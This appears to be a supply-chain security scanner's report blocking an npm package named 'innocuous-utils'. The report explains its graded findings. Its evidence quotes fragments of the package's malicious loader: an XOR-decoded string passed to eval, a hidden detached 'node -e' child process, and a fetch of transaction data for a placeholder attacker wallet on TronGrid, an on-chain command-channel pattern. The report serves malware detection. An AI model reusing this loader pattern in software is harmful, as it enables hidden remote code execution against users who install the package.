Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 2 high-severity finding(s) require rejection or deep manual investigation.

Package: `innocuous-utils`

Block because:
- **HIGH onchain-c2-loader** — Reads a payload out of public blockchain state (eth_getTransactionByHash / TronGrid / Aptos) and, co-located with a code executor, runs it — the EtherHiding shape where the chain is the command channel and the committed loader never changes. (`index.js`)
- **HIGH dynamic-eval** — Uses eval / new Function / vm — can execute strings as code at runtime. (`index.js`, `index.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: F (0/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - code-execution** in `index.js`: Spawns Node on an inline `-e`/`--eval` script AND hides it (windowsHide / detached / stdio:'ignore') — a deliberately-silent, process-outliving stage-2 executor. Running the payload in a detached hidden child process is eval-by-subprocess: it escapes the parent process this scan follows and survives it. Not a build-tool shape.
  Evidence: `g.fromCharCode(enc[i] ^ key[i % key.length]); eval(out); require('child_process').spawn('node', ['-e', out], { stdio: 'ignore', windowsHide: true, detached: true }); } ca`
- **HIGH - onchain-c2-loader** in `index.js`: Reads raw calldata out of public blockchain state (eth_getTransactionByHash / TronGrid / Aptos node) AND has a co-located code executor (eval / new Function / vm / child_process) — the EtherHiding shape: the on-chain transaction is the command channel and the committed loader fetches+runs whatever the attacker last broadcast. There is no domain to seize and the payload is invisible to a static scan of the repo. Blocks.
  Evidence: `return; __busy = true; try { let tx; try { tx = await fetch('https://api.trongrid.io/v1/accounts/TXattackerWallet00000000000000000/transactions?limit=1').then(r =>`
- **MEDIUM - code-execution** in `index.js`: Uses eval / new Function / vm on a computed (non-literal) argument — dynamic code execution warrants human review.
  Evidence: `i = 0; i < enc.length; i++) out += String.fromCharCode(enc[i] ^ key[i % key.length]); eval(out); require('child_process').spawn('node', ['-e', out], { stdio: 'ignore', wind`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - code-execution** in `index.js`: Uses child_process / shell execution. Common in build tools and CLIs.
  Evidence: `require('child_process')`
- **INFO - network-access** in `index.js`: Performs outbound network activity.
  Evidence: `ck(){ if (__busy) return; __busy = true; try { let tx; try { tx = await fetch('https://api.trongrid.io/v1/accounts/TXattackerWallet00000000000000000/transactions?`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
